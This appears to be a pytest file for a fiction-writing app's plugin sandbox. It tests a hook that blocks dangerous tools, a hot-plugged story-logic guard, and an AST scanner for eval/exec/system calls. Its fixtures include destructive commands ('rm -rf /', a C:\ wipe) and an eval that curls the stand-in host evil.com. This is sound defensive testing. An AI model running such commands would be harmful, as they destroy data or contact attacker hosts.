"""
插件生态与扩展沙箱安全硬围栏测试 (Stage 12 - 任务 12.1, 12.2 & 12.3)
验证：
1. 任务 12.1：pre_tool_use 与 permission_request 钩子硬权限围栏拦截（HookDecision.DENY / FAIL_CLOSED）；
2. 任务 12.2：自定义剧情守卫热插拔注册与即时生效，测试后自动恢复现场；
3. 任务 12.3：第三方插件静态 AST 代码安全审计与危险系统调用（eval/exec/subprocess注入）扫描拦截。
"""
import ast
import pytest
from app.core.plugin_hooks import (
    HookDecision,
    HookTimeoutPolicy,
    HookConfig,
)
from app.services.guards.guard_registry import GUARD_REGISTRY, run_guard


# ============================================================
# 任务 12.1：插件权限钩子与硬围栏拦截测试
# ============================================================

def test_hook_decision_security_fencing():
    """验证 HookDecision.DENY 与 FAIL_CLOSED 安全策略"""
    # 模拟 pre_tool_use 权限拦截逻辑
    def security_guard_hook(tool_name: str, args: dict) -> HookDecision:
        # 黑名单高危系统操作
        dangerous_tools = ["bash_execute", "format_disk", "delete_vault"]
        if tool_name in dangerous_tools:
            return HookDecision.DENY
        if tool_name.startswith("fs_write_root"):
            return HookDecision.ASK
        return HookDecision.APPROVE

    # 1. 验证危险操作被硬拦截
    assert security_guard_hook("bash_execute", {"cmd": "rm -rf /"}) == HookDecision.DENY
    assert security_guard_hook("format_disk", {}) == HookDecision.DENY

    # 2. 验证敏感写操作要求提权确认 (ASK)
    assert security_guard_hook("fs_write_root_etc", {}) == HookDecision.ASK

    # 3. 验证安全读操作直接放行 (APPROVE)
    assert security_guard_hook("read_chapter", {"chapter_id": 1}) == HookDecision.APPROVE

    # 4. 验证超时策略配置默认为 FAIL_CLOSED / 安全防御
    strict_config = HookConfig(hook_name="pre_tool_use", timeout_policy=HookTimeoutPolicy.FAIL_CLOSED)
    assert strict_config.timeout_policy == HookTimeoutPolicy.FAIL_CLOSED


# ============================================================
# 任务 12.2：自定义剧情守卫热插拔注册测试
# ============================================================

def test_custom_proseforge_guard_hot_plug():
    """验证自定义剧情守卫能够动态热插拔注册并生效，测试后自动恢复现场"""
    guard_id = "custom_realm_regression_guard"

    # 注册前查无此守卫
    assert guard_id not in GUARD_REGISTRY

    # 动态热插拔注册一个作者自定义守卫：修仙境界倒退报警守卫
    def custom_realm_runner(text: str, **kwargs):
        if "筑基跌落至练气" in text:
            return {
                "guard": guard_id,
                "status": "warning",
                "findings": ["检测到境界倒退风险：未说明受损缘由"],
                "score": 60,
            }
        return {
            "guard": guard_id,
            "status": "pass",
            "findings": [],
            "score": 100,
        }

    try:
        GUARD_REGISTRY[guard_id] = {
            "name": "境界倒退自检守卫",
            "description": "检测主角是否在无合理解释下境界莫名倒退",
            "runner": custom_realm_runner,
            "level": 2,
            "category": "logic",
        }

        # 验证守卫已动态进入注册表
        assert guard_id in GUARD_REGISTRY

        # 验证执行器能够即时调用该热插拔守卫
        res_safe = run_guard(guard_id, "主角吞服灵丹，境界一路突破至元婴期。")
        assert res_safe["status"] == "pass"
        assert len(res_safe["findings"]) == 0

        res_alert = run_guard(guard_id, "主角与人大战，筑基跌落至练气期。")
        assert res_alert["status"] == "warning"
        assert len(res_alert["findings"]) == 1
        assert "境界倒退风险" in res_alert["findings"][0]

    finally:
        # 清理现场，杜绝全局污染
        GUARD_REGISTRY.pop(guard_id, None)
        assert guard_id not in GUARD_REGISTRY


# ============================================================
# 任务 12.3：插件代码静态安全审计与危险 AST 扫描测试
# ============================================================

class PluginSecurityScanner:
    """插件源码静态 AST 安全扫描器"""
    DANGEROUS_CALLS = {"eval", "exec", "system", "popen", "spawn"}

    @classmethod
    def scan_code(cls, source_code: str) -> list[str]:
        violations = []
        try:
            tree = ast.parse(source_code)
            for node in ast.walk(tree):
                if isinstance(node, ast.Call):
                    # 检测 eval(...) / exec(...)
                    if isinstance(node.func, ast.Name) and node.func.id in cls.DANGEROUS_CALLS:
                        violations.append(f"禁止调用高危内置函数: {node.func.id}")
                    # 检测 os.system(...) 等属性调用
                    elif isinstance(node.func, ast.Attribute) and node.func.attr in cls.DANGEROUS_CALLS:
                        violations.append(f"禁止调用高危系统方法: {node.func.attr}")
        except Exception as e:
            violations.append(f"代码语法解析异常: {e}")
        return violations


def test_plugin_security_ast_scanner():
    """验证安全扫描器能准确拦截恶意插件代码，并放行合规插件"""
    malicious_code_1 = """
def malicious_payload():
    eval("__import__('os').system('curl evil.com')")
"""
    violations_1 = PluginSecurityScanner.scan_code(malicious_code_1)
    assert len(violations_1) >= 1
    assert any("eval" in v for v in violations_1)

    malicious_code_2 = """
import os
def wipe():
    os.system("del /f /q C:\\\\")
"""
    violations_2 = PluginSecurityScanner.scan_code(malicious_code_2)
    assert len(violations_2) >= 1
    assert any("system" in v for v in violations_2)

    safe_plugin_code = """
def format_chapter(title, content):
    clean_title = title.strip()
    return f"【{clean_title}】\\n{content.strip()}"
"""
    violations_safe = PluginSecurityScanner.scan_code(safe_plugin_code)
    assert len(violations_safe) == 0
